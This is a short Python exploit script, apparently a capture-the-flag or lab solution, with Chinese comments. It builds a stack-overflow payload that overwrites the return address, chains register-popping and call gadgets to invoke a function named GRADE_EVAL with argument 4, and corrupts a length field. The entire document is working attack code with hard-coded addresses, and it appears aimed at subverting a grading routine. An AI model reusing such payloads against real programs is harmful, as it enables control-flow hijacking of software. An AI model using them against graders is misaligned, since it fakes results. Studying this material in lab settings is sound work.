#!/usr/bin/env python3
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)

GRADE_EVAL  = 0x401677
GADGET_POP  = 0x40189a
GADGET_CALL = 0x401880
R12_SLOT    = 0x7fffffffdb20
LEN_OVERRIDE = 0xA0

# expr 前 128 字节：memcpy 时被搬到 rbp+0 起
expr  = b"\x00" * 8                 # [0:8]   saved rbp
expr += p64(GADGET_POP)             # [8:16]  返回地址 -> POP
expr += p64(0)                      # [16:24] rbx = 0
expr += p64(1)                      # [24:32] rbp = 1
expr += p64(R12_SLOT)              # [32:40] r12 -> 函数指针槽
expr += p64(4)                      # [40:48] r13 = 4 -> edi
expr += p64(0)                      # [48:56] r14 = 0 -> rsi
expr += p64(0)                      # [56:64] r15 = 0 -> rdx
expr += p64(GADGET_CALL)            # [64:72] CALL
expr += p64(0)                      # [72:80] 收尾
expr += p64(GRADE_EVAL)             # [80:88] 函数指针槽
expr += b"D" * (128 - 88)

logmsg = b"E" * 128
len_field = p32(LEN_OVERRIDE)

payload = expr + logmsg + len_field
sys.stdout.buffer.write(payload)
